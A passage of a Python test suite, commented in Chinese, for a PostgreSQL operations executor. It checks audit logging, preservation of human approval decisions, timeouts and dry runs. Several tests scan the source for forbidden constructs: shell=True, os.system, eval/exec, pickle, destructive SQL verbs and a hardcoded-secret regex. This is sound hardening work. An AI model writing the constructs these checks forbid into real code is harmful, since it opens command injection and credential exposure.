    DSN 刻意不含口令: 安全硬规则②禁止测试夹具里出现凭据形状的字面量。
    """
    if _has_pg_driver():
        pytest.skip("本机已装 PG 驱动, 本用例只验驱动缺失分支")
    monkeypatch.setenv(store._ENV_PG_DSN, "postgresql://localhost:5432/pgops")
    got, err = executor.pg_readonly(executor._INVALID_INDEX_SQL)
    assert got == []
    assert err == store.PG_UNAVAILABLE
    assert "postgresql://" not in err


def test_writeback_failure_turns_success_into_incorrect(rooted, monkeypatch):
    """红线②: 脚本 0 退出但审计回写失败 ⇒ **incorrect**。

    这是最容易被写成 correct 的一格: "动作明明成功了"。但回写不进去意味着台账里
    没有这次执行的终态, 下一轮断点续跑会把它当"没跑过"再跑一遍 —— 对不可撤销的
    运维动作(清日志/回收空间)那就是重复执行。宁可判故障。
    """
    monkeypatch.setattr(store, "decide_audit",
                        lambda *a, **k: {"ok": False, "rows": 0, "ids": [],
                                         "matched": False, "error": "db_locked"})
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    assert res["execute_result"] == executor.R_OK       # 脚本确实成功了
    assert res["verdict"] == executor.V_INCORRECT       # 但整件事判故障
    assert res["ok"] is False
    assert "audit:writeback:db_locked" in res["degraded"]
    # audit_id 仍要回显播种行的 id: 查不到 id 就无法定位是哪一行没写进去
    assert res["audit_id"] == audits()[0]["audit_id"]
    assert audits()[0]["execute_result"] == ""          # 回写确实没生效
    assert store.recent_fail_count(window_minutes=policy.FAIL_WINDOW_MINUTES)["count"] == 1


def test_writeback_never_overrides_a_human_rejection(rooted, monkeypatch):
    """Executor 代填 `human_decision` 时**不得覆盖**已有的人工裁决。

    `_decision_of` 只在原值为空/非法时才代填 approved; 人已判 rejected 就保持
    rejected。否则"人工否决过的动作"在台账里会变成"人工批准过", 而 review 的量化
    准入恰恰是按 human_decision 统计准确率的 —— 覆盖等于伪造评审样本。
    """
    rb = mk_rb()
    seed_audit(rb, human_decision=store.DECISION_REJECTED)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    assert res["execute_result"] == executor.R_OK
    row = audits()[0]
    assert row["human_decision"] == store.DECISION_REJECTED
    assert row["execute_result"] == executor.R_OK
    assert row["is_false_alert"] == 0


def test_writeback_preserves_false_alert_flag(rooted, monkeypatch):
    """误报标记同样不得被冲掉: `decide_audit` 见 false_alert 会把 is_false_alert 置 1。"""
    rb = mk_rb()
    seed_audit(rb, human_decision=store.DECISION_FALSE_ALERT)
    stub_policy(monkeypatch)
    executor.execute_runbook(rb, dry_run=False)
    row = audits()[0]
    assert row["human_decision"] == store.DECISION_FALSE_ALERT
    assert row["is_false_alert"] == 1


def test_persist_false_skips_writeback_but_keeps_ledger(rooted, monkeypatch):
    """`persist=False` 只关"回写审计", **不关**"执行留痕"。

    `_ledger` 刻意不受 persist 控制: 若两者一起关, 干跑/演练一次就在台账上什么都不
    留, 而"跑过什么"恰恰是熔断计数与事后追责的唯一依据。
    """
    rb = mk_rb()
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True, persist=False)
    assert res["execute_result"] == executor.R_DRY_RUN
    assert res["verdict"] == executor.V_CORRECT
    assert res["audit_id"] == "none"        # 没回写
    assert audits() == []                   # 也没播过审计行
    hit = ledger_rows(event=executor.EVENT_EXEC)
    assert len(hit) == 1                    # 但留痕照记
    assert hit[0]["ref_id"] == rb["runbook_id"]


def test_exception_inside_execute_is_ledgered_as_incorrect(rooted, monkeypatch):
    """兜底 except: 内部炸了也要记 execute+incorrect, 且只回类名(红线⑩)。

    不记就等于静默失败: 回路自认为一切正常, 而动作压根没跑完。
    """
    def boom(_name):
        raise RuntimeError("internal detail with /abs/path and SELECT 1")

    monkeypatch.setattr(executor, "script_path", boom)
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    assert_result_shape(res)
    assert res["execute_result"] == executor.R_FAILED
    assert res["verdict"] == executor.V_INCORRECT
    assert res["ok"] is False
    assert res["detail"] == "RuntimeError"          # 只有类名, 没有消息体
    assert "executor:RuntimeError" in res["degraded"]
    assert len(ledger_rows(event=executor.EVENT_EXEC,
                           verdict=executor.V_INCORRECT)) == 1
    # 异常路径不发通知(它 return 在 _notify_of 之前): 留痕靠台账, 不靠通知
    assert res["notify_id"] == "none"
    assert notifies(rb["runbook_id"]) == []


def test_result_never_leaks_paths_or_stacks(rooted, monkeypatch):
    """红线⑩的机械扫描: 整个返回结构里不得出现工作区绝对路径、堆栈或 SQL 片段。"""
    import json
    write_script(REAL_SCRIPT, STUB_FAIL)
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    blob = json.dumps(res, ensure_ascii=False, default=str)
    for banned in (str(rooted), "Traceback", "pgops_executor_service.py",
                   "SELECT ", "DROP ", SENTINEL):
        assert banned not in blob, banned
    assert res["verdict"] == executor.V_INCORRECT


def test_l1_approved_run_reports_the_rechecked_route(rooted, monkeypatch):
    """L1 动作带 `approved=True` 可跑; 复检把档位压到 L1 时**不触发降档拒绝**。

    降档拒绝只对 `dispatch=auto` 生效: auto 的授权前提是"L2 且维护窗内", 复检发现
    不在 L2 就等于授权失效。approve 的授权来自人, 与档位无关, 故 L1 复检结果照跑。
    """
    rb = mk_rb(dispatch=planner.DISPATCH_APPROVE)
    seed_audit(rb)
    stub_policy(monkeypatch, route=policy.L1, ceiling_effective=policy.L1)
    denied = executor.execute_runbook(rb, dry_run=False)
    assert denied["reason"] == executor.DENY_APPROVAL       # 没带批准 ⇒ 拒
    assert denied["verdict"] == executor.V_UNKNOWN

    raw_exec("UPDATE ops_audit SET execute_result='' WHERE runbook_id=?",
             (rb["runbook_id"],))
    res = executor.execute_runbook(rb, approved=True, dry_run=False)
    assert res["execute_result"] == executor.R_OK
    assert res["route"] == policy.L1        # 回显的是**复检后**的档位, 不是 Runbook 的
    assert res["dispatch"] == planner.DISPATCH_APPROVE


# ============================== 源码级契约扫描(蓝本 BUG#1/#2 的复发防线)
@pytest.fixture(scope="module")
def src_code() -> str:
    """生产源码**去掉 docstring 与整行注释**后的纯代码面。

    不剥文档串就必然假失败: 模块 docstring 里逐字写着 `subprocess.run(cmd, shell=True)`
    与 `os.system` 作蓝本对照, 还写着 `CREATE INDEX CONCURRENTLY`。要钉的是"代码里
    没有这些", 不是"文件里没提到这些"。
    """
    return _code_only(Path(executor.__file__).read_text(encoding="utf-8"))


def test_source_never_uses_shell_true(src_code):
    """安全硬规则③ + ①: 参数列表 + shell=False, 且没有 eval/exec/compile/pickle。"""
    assert "shell=False" in src_code
    assert "shell=True" not in src_code
    assert "os.system" not in src_code
    assert "os.popen" not in src_code
    # 硬规则①: `policy.evaluate(` 前有 `.`, 被 lookbehind 排除; 真裸调 eval( 才命中
    assert re.search(r"(?<![\w.])(eval|exec|compile)\s*\(", src_code) is None
    # 硬规则④: 不反序列化不可信数据(子进程 stdout 只走 json.loads)
    assert "pickle" not in src_code
    assert "marshal" not in src_code
    assert "yaml.load" not in src_code


def test_source_has_no_blacklist_and_no_destructive_action(src_code):
    """蓝本 BUG#2(两份黑名单) + 契约⑦: Executor 不自带黑名单, 也没有任何破坏性动作。

    "删索引永不自动执行"的落地方式是**没登记过的动作结构上产不出 Runbook**(闸①就拒),
    而不是 Executor 自己抄一份 DANGEROUS_ACTIONS —— 抄第二份就是蓝本踩过的坑。
    """
    assert "DANGEROUS_ACTIONS" not in src_code
    up = src_code.upper()
    for verb in ("DROP ", "DELETE ", "TRUNCATE ", "ALTER ", "INSERT ", "UPDATE "):
        assert verb not in up, f"执行面源码里出现了写/删 SQL 关键字 {verb.strip()}"
    for word in ("drop_index", "drop_table", "truncate"):
        assert word not in src_code
    # PLAYBOOK 是唯一的动作来源: 里面不得有任何删除类动作
    for row in planner.PLAYBOOK:
        key = str(row["action_key"])
        for word in ("drop", "delete", "truncate", "remove"):
            assert word not in key
        assert row["risk_level"] == "low"
        if row["ceiling"] == policy.L2:      # 能自动跑的必须真有脚本
            assert str(row["script"]).endswith(".py")


def test_invalid_index_sql_is_readonly():
    """契约⑧: INVALID 索引探测是**纯只读** SELECT —— 只报告不处置, 连接词都不给。"""
    sql = executor._INVALID_INDEX_SQL.upper()
    assert sql.startswith("SELECT ")
    assert "INDISVALID = FALSE" in sql       # 查的确实是 CONCURRENTLY 失败残留
    for verb in ("DROP", "DELETE", "TRUNCATE", "ALTER", "INSERT", "UPDATE",
                 "CREATE", "GRANT", ";"):
        assert verb not in sql


def test_source_has_no_hardcoded_secret(src_code):
    """安全硬规则②: 密钥/DSN 一律走 env, 源码里不得出现字面量。"""
    pat = r"(api_key|apikey|secret|password|passwd|token|private_key)\s*=\s*[\"']"
    assert re.search(pat, src_code) is None
    assert "postgresql://" not in src_code   # DSN 只从 PGOPS_PG_DSN 取


def test_argv_vocabulary_is_closed_in_source(src_code):
    """契约①: 传给子进程的长选项只有三个, 且都来自白名单/自生成 ID。

    闭合词表是"注入无处落脚"的结构性保证: 新增一个选项就等于新增一条把外部文本
    送进 argv 的通道, 必须让这条用例红一次, 逼人来复核。
    """
    assert set(re.findall(r'"(--[a-z-]+)"', src_code)) == {
        "--action", "--runbook-id", "--dry-run"}


# ================================================ 批量入口 execute_plan / run_execute
#: `execute_plan()` 的对外键集(红线③: 恒定 11 键, 空计划与非 dict 入参同样满足)
EXEC_PLAN_KEYS = ("ok", "verdict", "exec_time", "elapsed_ms", "candidates",
                  "executed", "skipped", "results", "action_key", "execute_result",
                  "degraded")

#: `status()` 的对外键集(恒定 14 键)
EXEC_STATUS_KEYS = ("ok", "scope", "scripts_root_exists", "scripts_registered",
                    "scripts_resolved", "scripts_missing", "resolved",
                    "timeout_seconds", "dry_run_default", "notify_enabled",
                    "fail_window_minutes", "recent_fail_count", "fail_count_ok",
                    "playbook_actions")


def test_execute_plan_shape_is_constant(env):
    """空计划: 键集恒 11, 计数全 0, verdict=correct(没东西可跑不是故障)。"""
    res = executor.execute_plan({})
    assert tuple(res) == EXEC_PLAN_KEYS
    assert res["candidates"] == 0
    assert res["executed"] == 0
    assert res["skipped"] == 0
    assert res["results"] == []
    assert res["verdict"] == executor.V_CORRECT
    assert res["ok"] is True
    assert res["action_key"] == "none"
    assert res["execute_result"] == executor.R_SKIPPED
    assert res["degraded"] == []
    assert res["exec_time"] and res["elapsed_ms"] >= 0.0


def test_execute_plan_rejects_non_dict(env):
    """非 dict 入参: 不抛, 判 unknown(不敢报 correct), 降级串固定。"""
    for bad in (None, "boom", 42):
        res = executor.execute_plan(bad)
        assert res["degraded"] == ["plan:not_dict"]
        assert res["verdict"] == executor.V_UNKNOWN
        assert res["ok"] is False
        assert res["results"] == []
        assert res["candidates"] == 0


def test_execute_plan_only_picks_executable_dispatches(rooted, monkeypatch):
    """闸③在批量入口同样成立: suggest(L0) 永远不跑, approve(L1) 必须显式批准。

    `candidates` 只数**被挑中**的 runbook ⇒ L0 建议项连候选都不是, 不会被
    "跑了一半才发现不该跑"。
    """
    stub_policy(monkeypatch)
    auto = mk_rb(runbook_id="rb-auto", action_key="act_auto")
    appr = mk_rb(runbook_id="rb-appr", action_key="act_appr",
                 dispatch=planner.DISPATCH_APPROVE)
    sugg = mk_rb(runbook_id="rb-sugg", action_key="act_sugg",
                 dispatch=planner.DISPATCH_SUGGEST, route=policy.L0,
                 ceiling_effective=policy.L0, autonomy=policy.L0)
    plan = {"runbooks": [auto, appr, sugg]}

    res = executor.execute_plan(plan, persist=False, notify_on=False,
                                dry_run=True, now=IN_WINDOW)
    assert res["candidates"] == 1
    assert res["executed"] == 1
    assert res["skipped"] == 0
    assert len(res["results"]) == 1
    assert res["results"][0]["runbook_id"] == "rb-auto"
    assert res["verdict"] == executor.V_CORRECT
    # 汇总的 action_key/execute_result 取 results[0](对外的"这轮跑了什么")
    assert res["action_key"] == "act_auto"
    assert res["execute_result"] == executor.R_DRY_RUN

    approved = executor.execute_plan(plan, approved=True, persist=False,
                                     notify_on=False, dry_run=True, now=IN_WINDOW)
    assert approved["candidates"] == 2
    assert approved["executed"] == 2
    assert {r["runbook_id"] for r in approved["results"]} == {"rb-auto", "rb-appr"}


def test_execute_plan_passes_plan_degraded_through(rooted, monkeypatch):
    """上游(Planner)的降级串去重后透传, 且子结果的降级上浮到汇总面。

    不允许静默失败(红线②): 规划阶段就已经降级的项, 执行汇总里必须还看得见。
    """
    stub_policy(monkeypatch)
    plan = {"runbooks": [mk_rb()], "degraded": ["x:one", "x:one", "x:two"]}
    res = executor.execute_plan(plan, persist=False, notify_on=False,
                                dry_run=True, now=IN_WINDOW)
    assert res["degraded"][:2] == ["x:one", "x:two"]     # 去重且保序
    # PG 探测被关(_isolate) ⇒ 子结果的 unknown 缺口必须上浮, 不能被批量入口吞掉
    assert "pg:invalid_index:disabled" in res["degraded"]


def test_execute_plan_caps_at_planner_limit(rooted, monkeypatch):
    """截断上限只有 planner 一处真值, 且 `candidates` 记的是**截断前**的候选数。

    截断必须留痕: 静悄悄丢掉几条 runbook 等于让观测面看不到"这轮没跑完"。
    """
    stub_policy(monkeypatch)
    monkeypatch.setenv(planner._ENV_MAX_RUNBOOKS, "1")
    assert planner.max_runbooks() == 1
    plan = {"runbooks": [mk_rb(runbook_id="rb-one", action_key="act_one"),
                         mk_rb(runbook_id="rb-two", action_key="act_two")]}
    res = executor.execute_plan(plan, persist=False, notify_on=False,
                                dry_run=True, now=IN_WINDOW)
    assert res["candidates"] == 2                        # 截断前
    assert len(res["results"]) == 1                      # 截断后
    assert res["results"][0]["runbook_id"] == "rb-one"   # 保序, 不是随机丢
    assert "executor:capped:2>1" in res["degraded"]


def test_execute_plan_verdict_is_the_worst_of_children(rooted, monkeypatch):
    """汇总 verdict 取**最坏**: 一条形状非法(unknown)就把整轮拖到 unknown。

    但 `ok` 仍为 True —— unknown 的含义是"不知道", 不是"故障"; 只有 incorrect
    才让 ok 落地为 False。这条分野一旦被"顺手统一"成 ok=verdict==correct,
    所有降级都会变成误报故障。
    """
    stub_policy(monkeypatch)
    good = mk_rb(runbook_id="rb-ok", action_key="act_ok")
    bad = mk_rb(runbook_id="rb-bad", action_key="act_bad")
    bad.pop("steps")                                     # ⇒ 闸① keys_missing=steps
    res = executor.execute_plan({"runbooks": [good, bad]}, persist=False,
                                notify_on=False, dry_run=True, now=IN_WINDOW)
    assert res["verdict"] == executor.V_UNKNOWN
    assert res["ok"] is True
    assert res["executed"] == 1
    assert res["skipped"] == 1
    assert res["results"][1]["reason"] == executor.DENY_SHAPE
    assert res["action_key"] == "act_ok"                 # 汇总仍取 results[0]


def test_execute_plan_reports_incorrect_when_any_child_fails(rooted, monkeypatch):
    """任一子项真故障(脚本非 0 退出)⇒ 整轮 incorrect + ok=False(不被成功项稀释)。"""
    stub_policy(monkeypatch)
    write_script("pgops_fail_stub.py", STUB_FAIL)
    good = mk_rb(runbook_id="rb-ok", action_key="act_ok")
    bad = mk_rb(runbook_id="rb-fail", action_key="act_fail",
                script="pgops_fail_stub.py")
    res = executor.execute_plan({"runbooks": [good, bad]}, persist=False,
                                notify_on=False, dry_run=False, now=IN_WINDOW)
    assert res["verdict"] == executor.V_INCORRECT
    assert res["ok"] is False
    assert res["executed"] == 2
    assert res["results"][0]["execute_result"] == executor.R_OK
    assert res["results"][1]["execute_result"] == executor.R_FAILED
    assert res["execute_result"] == executor.R_OK        # 仍取 results[0]


def test_execute_plan_does_not_forward_timeout(env):
    """批量入口**不接受** timeout 形参 ⇒ 超时只能来自 `timeout_seconds()`(env 单一真值)。

    蓝本给每个动作各自传超时, 于是"清理跑不完就被杀"要一处一处改; 这里从签名上
    堵死: 想调超时只有改 env 一条路, 观测面 `status()` 里看得见当前生效值。
    """
    import inspect
    assert "timeout" not in inspect.signature(executor.execute_plan).parameters
    assert "timeout" not in inspect.signature(executor.run_execute).parameters
    assert "timeout" in inspect.signature(executor.execute_runbook).parameters
    assert "timeout" in inspect.signature(executor.run_script).parameters


def test_run_execute_has_no_approved_knob(env):
    """端到端入口**结构上**没有 `approved` ⇒ 它只能跑 L2 自动项。

    L1 必须走显式 `execute_plan(..., approved=True)`(人工审批端点), 不可能被
    "顺手批准"。这是把授权面收窄到调用方自己写出来的那一次。
    """
    import inspect
    assert "approved" not in inspect.signature(executor.run_execute).parameters
    assert "approved" in inspect.signature(executor.execute_plan).parameters
    assert "approved" in inspect.signature(executor.execute_runbook).parameters


def test_run_execute_falls_back_to_planner(env, monkeypatch):
    """不传计划(或传了非 dict)⇒ 现问 Planner; 且内部**硬写 notify_on=False**。

    Planner 自己会在 L1/L2 分流时发通知, 执行面再发一遍就是重复打扰 ⇒ 规划阶段的
    通知权只属于 Planner, 执行阶段的通知权只属于 Executor。
    """
    seen: dict = {}

    def fake_plan(*args, **kwargs):
        seen.update(kwargs)
        return {"runbooks": [], "degraded": ["planner:stub"]}

    monkeypatch.setattr(planner, "run_plan", fake_plan)
    res = executor.run_execute(None, persist=False, notify_on=True, now=IN_WINDOW)
    assert seen["persist"] is False
    assert seen["notify_on"] is False        # 硬写: 不透传调用方的 True
    assert seen["now"] == IN_WINDOW
    assert "planner:stub" in res["degraded"]
    assert res["verdict"] == executor.V_CORRECT
    assert res["candidates"] == 0

    seen.clear()
    again = executor.run_execute("not a dict", persist=False, notify_on=False)
    assert seen["notify_on"] is False
    assert again["degraded"] == ["planner:stub"]


def test_run_execute_passes_dry_run_through(rooted, monkeypatch):
    """`dry_run` 是端到端入口唯一保留的执行旋钮(第一次接线靠它验通路)。"""
    stub_policy(monkeypatch)
    res = executor.run_execute({"runbooks": [mk_rb()]}, persist=False,
                               notify_on=False, dry_run=True, now=IN_WINDOW)
    assert res["results"][0]["execute_result"] == executor.R_DRY_RUN
    assert res["results"][0]["dry_run"] is True


# ============================================================== 观测面 status()
def test_status_shape_and_single_source_of_fail_window(env):
    """`status()` 键集恒 14; 熔断窗口只能来自 `policy.FAIL_WINDOW_MINUTES`。

    蓝本 BUG#1: Executor 自己抄了一份窗口分钟数, policy 改了它没改 ⇒ 观测面报的
    窗口和真正生效的窗口不是同一个数。这里把它钉成"只能引用, 不能写字面量"。
    """
    st = executor.status()
    assert tuple(st) == EXEC_STATUS_KEYS
    assert st["ok"] is True
    assert st["scope"] == "executor" == executor.SCOPE
    assert st["fail_window_minutes"] == policy.FAIL_WINDOW_MINUTES
    assert st["playbook_actions"] == len(planner.PLAYBOOK)
    # env 夹具的白名单根是空目录 ⇒ PLAYBOOK 里唯一带脚本的动作必然"缺失"
    assert st["scripts_root_exists"] is True
    assert st["scripts_registered"] == 1
    assert st["scripts_resolved"] == 0
    assert st["resolved"] == []
    assert st["scripts_missing"] == [f"{REAL_SCRIPT}:{executor.SCRIPT_MISSING}"]
    assert st["timeout_seconds"] == executor.DEFAULT_TIMEOUT == 900.0
    assert st["dry_run_default"] is False      # _isolate 显式 =off ⇒ 缺省真跑
    assert st["notify_enabled"] is True
    assert st["recent_fail_count"] == 0
    assert st["fail_count_ok"] is True


def test_status_resolves_scripts_when_present(rooted):
    """白名单根里有脚本 ⇒ 观测面立刻看得见(部署自检靠这一条, 不靠跑一次)。"""
    st = executor.status()
    assert st["resolved"] == [REAL_SCRIPT]
    assert st["scripts_resolved"] == 1
    assert st["scripts_missing"] == []


def test_status_reflects_env_knobs(env, monkeypatch):
    """观测面读的是**当前生效值**, 不是启动时快照 ⇒ 改 env 立刻反映出来。"""
    monkeypatch.setenv(executor._ENV_SCRIPTS_DIR, str(env / "nope"))
    monkeypatch.setenv(executor._ENV_TIMEOUT, "45")
    monkeypatch.setenv(executor._ENV_NOTIFY, "off")
    monkeypatch.setenv(executor._ENV_DRY_RUN, "on")
    st = executor.status()
    assert st["scripts_root_exists"] is False
    assert st["timeout_seconds"] == 45.0
    assert st["notify_enabled"] is False
    assert st["dry_run_default"] is True       # _off("on") 为 False ⇒ 缺省干跑


# ==================================================== timeout_seconds() 边界
def test_timeout_clamps_out_of_range(env, monkeypatch):
    """夹逼而非报错: 超时写错不该让整个执行面停摆, 但 0 秒不得把每次执行记成 timeout。

    0 秒超时的后果是熔断计数被打满(蓝本 30 秒超时的放大版)⇒ 夹逼是安全设计,
    且**夹逼不记降级**(配置能用, 只是被收敛), 与"解析不出来"区分开。
    """
    for raw, want in (("0", executor.MIN_TIMEOUT), ("-5", executor.MIN_TIMEOUT),
                      ("99999", executor.MAX_TIMEOUT), ("", executor.DEFAULT_TIMEOUT),
                      ("  12.5  ", 12.5)):
        monkeypatch.setenv(executor._ENV_TIMEOUT, raw)
        assert executor.timeout_seconds() == want, raw
    hits = [r for r in ledger_rows() if r["scope"] == "timeout_invalid"]
    assert hits == []


def test_timeout_invalid_falls_back_and_ledgers(env, monkeypatch):
    """解析不出来 ⇒ 回落 900 + 留痕(unknown, 不谎报 correct); 回显截断到 60 字符。"""
    monkeypatch.setenv(executor._ENV_TIMEOUT, "abc")
    assert executor.timeout_seconds() == executor.DEFAULT_TIMEOUT
    hit = [r for r in ledger_rows() if r["scope"] == "timeout_invalid"]
    assert len(hit) == 1
    assert hit[0]["event"] == executor.EVENT_SKIP        # 没跑子进程 ⇒ 不进熔断计数
    assert hit[0]["verdict"] == "unknown"
    assert hit[0]["detail"] == "raw=abc fallback=900.0"

    monkeypatch.setenv(executor._ENV_TIMEOUT, "x" * 100)
    assert executor.timeout_seconds() == executor.DEFAULT_TIMEOUT
    hit = [r for r in ledger_rows() if r["scope"] == "timeout_invalid"]
    assert len(hit) == 2
    assert hit[1]["detail"].startswith("raw=" + "x" * 60)
    assert "x" * 61 not in hit[1]["detail"]


def test_timeout_invalid_survives_a_missing_ledger_table(bare, monkeypatch):
    """台账表都没有也不得抛(红线②的反面: 留痕失败不能变成执行面崩溃)。"""
    monkeypatch.setenv(executor._ENV_TIMEOUT, "abc")
    assert executor.timeout_seconds() == executor.DEFAULT_TIMEOUT


def test_execute_runbook_uses_env_timeout(rooted, monkeypatch):
    """env 超时路径真的活着: 不传 timeout ⇒ 走 `timeout_seconds()` ⇒ 1 秒杀掉 sleep(3)。

    `execute_plan` 不透传 timeout, 所以这条是"批量执行的超时从哪来"的唯一答案。
    """
    stub_policy(monkeypatch)
    monkeypatch.setenv(executor._ENV_TIMEOUT, "1")
    write_script(REAL_SCRIPT, STUB_SLEEP)
    rb = mk_rb()
    seed_audit(rb)
    res = executor.execute_runbook(rb, dry_run=False, now=IN_WINDOW)
    assert_result_shape(res)
    assert res["execute_result"] == executor.R_TIMEOUT
    assert res["detail"] == "timeout>1s"
    assert res["verdict"] == executor.V_INCORRECT
    assert store.recent_fail_count(
        window_minutes=policy.FAIL_WINDOW_MINUTES)["count"] == 1


# ==================================================== 真引擎端到端(唯一可 skip)
@needs_opa
def test_real_engine_end_to_end_l2_auto(rooted):
    """不打桩, 真调 OPA: 维护窗内 + 置信 95 + low 风险 ⇒ L2 自动档真跑通。

    前面所有用例都用 `stub_policy` 把闸④喂成固定结果, 于是"OPA 到底会不会给 L2"
    这件事只有这一条用例在管。它 skip 掉就意味着整条链路的授权判定从未被真验过。
    """
    rc = policy.evaluate(REAL_ACTION, confidence=95.0, ceiling=policy.L2,
                         now=IN_WINDOW)
    assert rc["engine"] in (policy.ENGINE_HTTP, policy.ENGINE_EVAL), rc["degraded"]
    assert rc["route"] == policy.L2, f"degraded={rc.get('degraded')} checks={rc.get('checks')}"
    assert rc["locked"] is False

    rb = mk_rb()
    seed_audit(rb)
    res = executor.execute_runbook(rb, dry_run=False, now=IN_WINDOW)
    # PG_CHECK=off 是离线常态 ⇒ PG 探测必然降级; 除此之外真引擎路径不该有任何降级
    assert [d for d in res["degraded"] if not d.startswith("pg:")] == [], \
        "真引擎路径不该有任何降级"
    assert_result_shape(res)
    assert res["execute_result"] == executor.R_OK
    assert res["verdict"] == executor.V_CORRECT
    assert res["route"] == rc["route"]       # 回显的是复检后的档位
    assert res["reason"] == "none"           # 非 unknown ⇒ 理由收敛成 none
    assert res["notify_id"] != "none"        # L2 自动执行必须发 alert_auto
